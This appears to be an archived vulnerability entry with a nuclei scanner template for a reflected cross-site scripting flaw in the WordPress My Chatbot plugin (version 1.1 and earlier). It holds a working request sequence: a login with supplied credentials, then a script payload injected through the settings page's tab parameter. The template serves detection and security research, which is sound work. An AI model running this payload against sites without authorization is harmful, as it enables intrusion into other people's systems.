---
title: 'my-chatbot-xss: WordPress My Chatbot <= 1.1 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress My Chatbot
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/my-chatbot-xss.yaml
biupoc_url: https://poc.biu.life/ti/GMmqlpAMRzGR3XMPRebNagt-ROo5Y22ZCkcWQM_x8aQ0NOCDv-urHNJb3RLGlinHydC4UW16AdpD1GU2QuukkmMmjBgiEgxHS3oWRr8RHdGFGDe6oTY
references:
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/my-chatbot/my-chatbot-11-reflected-cross-site-scripting
- https://seguridadwp.es/vulnerabilidades-wp/2021/09/my-chatbot-my-chatbot-1-1-reflected-cross-site-scripting-b4284f19
- https://solidwp.com/blog/wordpress-vulnerability-report-september-2021-part-3/
- https://www.acunetix.com/vulnerabilities/web/wordpress-3-0-3-kses-library-cross-site-scripting-vulnerability-0-6-2-3-0-3/
- https://www.wordfence.com/threat-intel/protection/xss-cross-site-scripting?sortby=date&sort=desc&page=242
- https://www.scribd.com/document/750003702/nykaa
---

# my-chatbot-xss: WordPress My Chatbot <= 1.1 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GMmqlpAMRzGR3XMPRebNagt-ROo5Y22ZCkcWQM_x8aQ0NOCDv-urHNJb3RLGlinHydC4UW16AdpD1GU2QuukkmMmjBgiEgxHS3oWRr8RHdGFGDe6oTY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress My Chatbot
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress My Chatbot <= 1.1 is susceptible to cross-site scripting. The plugin does not sanitize or escape its tab parameter in the Settings page before outputting it back in an attribute.

## PoC

```yaml
id: my-chatbot-xss

info:
  name: WordPress My Chatbot <= 1.1 - Cross-Site Scripting
  author: dhiyaneshDk
  severity: high
  description: WordPress My Chatbot <= 1.1  is susceptible to cross-site scripting. The plugin does not sanitize or escape its tab parameter in the Settings page before outputting it back in an attribute.
  reference:
    - https://wpscan.com/vulnerability/c0b6f63b-95d1-4782-9554-975d6d7bbd3d
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-80
  metadata:
    max-request: 2
  tags: wordpress,wp-plugin,xss,authenticated,wpscan,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded
        Cookie: wordpress_test_cookie=WP%20Cookie%20check

        log={{username}}&pwd={{password}}&wp-submit=Log+In&testcookie=1
      - |
        GET /wp-admin/options-general.php?page=my-chatbot&tab=%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "</script><script>alert(document.domain)</script>"

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100b56218b25cac999f3130f9af47737f15caa7556bece64a826fe6474979a382f8022100bd02cc9775413af42e9123afe1b916830d563a5f4af8c8cc015b7135afd58c7b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_my-chatbot-xss-wordpress-my-chatbot-1-1-cross-site-scripting.yaml`](../../pocs/2025/2025_my-chatbot-xss-wordpress-my-chatbot-1-1-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/my-chatbot-xss.yaml
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/my-chatbot/my-chatbot-11-reflected-cross-site-scripting
- https://seguridadwp.es/vulnerabilidades-wp/2021/09/my-chatbot-my-chatbot-1-1-reflected-cross-site-scripting-b4284f19
- https://solidwp.com/blog/wordpress-vulnerability-report-september-2021-part-3/
- https://www.acunetix.com/vulnerabilities/web/wordpress-3-0-3-kses-library-cross-site-scripting-vulnerability-0-6-2-3-0-3/
- https://www.wordfence.com/threat-intel/protection/xss-cross-site-scripting?sortby=date&sort=desc&page=242
- https://www.scribd.com/document/750003702/nykaa
